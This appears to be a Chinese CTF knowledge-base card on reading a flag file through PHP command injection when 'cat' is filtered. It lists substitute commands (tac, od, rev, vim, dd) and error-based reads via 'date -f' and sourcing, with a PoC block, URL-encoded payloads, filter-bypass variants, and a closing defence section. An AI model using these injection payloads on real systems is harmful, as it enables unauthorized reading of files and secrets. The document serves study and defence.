---
id: web-php-rce-alternate-file-read-commands-error-oracle
title: cat 被过滤或不可用时的替代文件读取命令矩阵：tac/head/tail/rev/od/vim/man/dd 与 date/点号报错读取
type: scenario
domain: web
path: web/php/rce
technique: shell-alternate-file-read-commands
aliases:
- 替代 cat 读文件
- CTF 读取文件命令
- tac 读 flag
- od 读文件
- date -f 报错读取
- vim man 读文件
tags:
- ctf
- command-injection
- shell
- file-read
- od
- error-based
- linux
- bypass
cve: []
severity: medium
confidence: high
status: verified
created: '2026-11-14'
updated: '2026-11-14'
verification:
  verified_by: verifier-V735
  verified_at: '2026-11-14T06:36:48+08:00'
  notes: 已对照原文与 37 张截图逐张核对：13-37 的 cat/tac/more/less/head/tail/nl/sed/sort/uniq/rev/rev|rev/od -c/vim(F12)/man/paste/grep {/file -f/dd/diff 及 date -f、点号、直接执行报错读取与卡一致；图 08/12 起回显 flag{this_is_a_flag}，图 01-07 为另一环境回显 flag{Test!}，已在 PoC 注中如实区分。修正：grep { 原理改为字面匹配（非“重复次数语法”）、file -f 归类为报错回显、移除指向已 reject 草稿 web-php-rce-command-filter-filename-glob-split-octal-b64 的失效关联链接（改为 web-php-rce-command-name-blacklist-equivalent-rewrites）。原 worker 将文件名/关键词过滤绕过草稿 reject 的理由成立：既有卡 web-php-rce-command-name-blacklist-equivalent-rewrites 已覆盖引号/反斜杠/八进制/base64/通配符等价改写同一场景。未验证点：未在本机复跑；无 sources/source_url；bzmore/bzless 仅有原文文字无独立截图。
---

## 一句话结论

当 `cat` 被禁用、过滤或需要变换输出才能过 WAF 时，Linux 上大量命令都能打开文件并把内容送到 stdout：`tac`、`more`/`bzmore`、`less`/`bzless`、`head`、`tail`、`nl`、`sed p`、`sort`、`uniq`、`rev`（可再 `| rev` 还原）、`od -c`、`vim`/`vi`、`man`、`paste`、`grep {`、`file -f`、`dd if=`、`diff` 均可直接读出文件内容；`date -f /f*` 与 `. /f*`/直接执行 `/f*` 还能把文件内容嵌进报错消息，用 `2>&1` 捕获后回显。

## 原理

- **这些命令的共同点**：它们都需要读取目标文件作为输入并产生输出——分页器（more/less）、查看器（head/tail/nl/sed/sort/uniq/rev/od/paste/grep/diff）、编辑器/帮助（vim/man）、格式工具（file/dd）。黑名单只禁 `cat` 字样时，这些语义等价的程序不在规则内。
- **输出变换类**：`rev` 反转行的字符顺序（需再 `| rev` 还原或人工逆序）、`od -c` 输出八进制地址+字符转储（去掉 `0000020` 之类地址列即可，或 `F12` 直接看渲染结果）、`sort`/`uniq`/`paste` 会对多文件/行做重排，单行 flag 通常原样输出、多行时需还原顺序。
- **grep 的 `{` 用法**：`grep { /f*` 以 `{` 作为模式（GNU grep 中未写成 `\{` 的 `{` 按字面匹配），flag 行因内容含 `{` 被整行打印；并非匹配所有行，而是 flag 内容恰好含 `{`。
- **file -f 实为报错回显**：`file -f /f*` 让 file 把文件内容当作“待检查文件名列表”逐行打开，输出 `flag{...}: cannot open ...`，flag 出现在报错里而非正常输出（原文截图 32）。
- **报错读取**：`date -f /f*` 会把文件内容当作日期格式逐行解析，失败行以 `date: invalid date '内容'` 写入 stderr；`a=$(date -f /f* 2>&1);echo $a;` 把 stderr 合并进变量再回显。类似地 `. /f*`（点号 source 文件）与直接执行 `/f*` 会让 shell 试图把文件内容当命令执行，命令不存在的报错里带有原始行内容（`/flag: line 1: 内容: command not found`）。前者只需读权限，后者需要执行权限。
- **为什么值得单列**：在某些题目里 `cat` 被别名/黑名单/函数覆盖，或输出需要变形才能绕过回显过滤（如 rev 逆序、od 编码、把内容藏进报错），替代命令比继续绕 cat 更省事；这些命令同样适用于 `system()` 回显、反弹 shell、命令注入盲注之外的场景。

## 触发条件

- 存在命令执行/回显能力（webshell、`system`/`shell_exec` 等），目标文件可读。
- `cat` 被过滤/禁用，或直接输出会被 WAF/回显规则拦；需要替代命令或变换输出。
- 对报错读取：错误输出会返回给攻击者（`2>&1` 可用），或执行点本身显示 stderr。

## 利用步骤

1. 确认可执行命令与目标路径：`ls /`、`id`。
2. 直接输出类：`tac /f*`、`more /f*`、`less /f*`、`head /f*`、`tail /f*`、`nl /f*`、`sed p /f*`、`sort /f*`、`uniq /f*`、`paste /f*`、`grep { /f*`、`vim /f*`、`man /f*`、`dd if=/flag`（dd 需要完整文件名）。
3. 变换输出类：`rev /f*` 得倒序 flag，`rev /f* | rev` 还原；`od -c /f*` 得八进制/字符转储，删除地址列或按编码还原。
4. 报错读取：`a=$(date -f /f* 2>&1);echo $a;`；或 `a=$(. /f* 2>&1);echo $a;`（读权限）；或 `a=$(/f* 2>&1);echo $a;`（执行权限）；`file -f /f*` 则把内容带进 file 的“cannot open”报错。URL 提交时整段编码：`a%3D%24(date%20-f%20%2Ff*%202%3E%261)%3Becho%20%24a%3B`。
5. 对比读取：`diff /f* /etc/passwd` 通过差异行获取文件内容（适合已知参考文件）。

## PoC

```bash
tac /f*
more /f*; bzmore /f*
less /f*; bzless /f*
head /f*; tail /f*
nl /f*
sed p /f*
sort /f*; uniq /f*
rev /f*; rev /f* | rev
od -c /f*
vim /f*; vi /f*
man /f*
paste /f*
grep { /f*
dd if=/flag
file -f /f*   # 报错回显：flag{...}: cannot open ...

# 报错读取
a=$(date -f /f* 2>&1);echo $a;
a=$(. /f* 2>&1);echo $a;
a=$(/f* 2>&1);echo $a;
diff /f* /etc/passwd
```

原文前半部分在终端（VM-0-13-centos，图 01-06）与 PHP `system($_POST[cmd])` 页面（图 07）执行，回显 `flag{Test!}`；替代读取命令部分在另一环境/页面（图 12-37）执行，回显 `flag{this_is_a_flag}`。`date -f`/点号/直接执行的截图显示 `date: invalid date 'flag{this_is_a_flag}'` 与 `/flag: line 1: ...: command not found` 报错中带出内容；`grep {`、`file -f`（报错 `cannot open`）、`diff` 的结果亦与上述一致。

## 变体与关联

- 若替代命令的程序名也被黑名单，可用路径全写（`/usr/bin/tac`）、引号拆分或通配符调用（如 `/bin/c?t` 另类还原 cat）。
- 输出变换可叠加：`rev`、`od`、`base64`、`xxd` 等把内容变形后回显，避开内容过滤；报错读取可把 `2>&1` 与管道、命令替换组合。
- 只禁 `cat` 时可直接换等价命令；若文件名也被过滤，配合通配符/字符类（见关联卡）。
- 关联：[[web-php-rce-command-name-blacklist-equivalent-rewrites]]、[[web-php-rce-short-command-od-wildcard-octal-root-read]]、[[web-php-rce-command-injection-space-slash-filter-bypass]]、[[binary-pwn-sandbox-escape-nodejs-vm-waf-reflect-ownkeys-bypass]]。

## 检测与防御

- 命令执行防护不要依赖 `cat` 等关键字黑名单；用固定命令白名单 + 参数校验，禁止用户控制整条 shell 命令。
- 审计日志关注非常规读取行为：`tac`/`od`/`rev`/`sed p`/`grep {`/`date -f`/`file -f` 对系统文件的调用、`2>&1` 捕获报错、对 `/flag` 等敏感路径的访问。
- 对回显内容做敏感信息检测（flag 格式、密钥格式）而不是只过滤 `cat`；限制 web 进程可读文件范围与命令执行权限。
- 报错读取的根源是把 stderr 暴露给用户：隐藏详细错误、关闭回显、最小化输出。
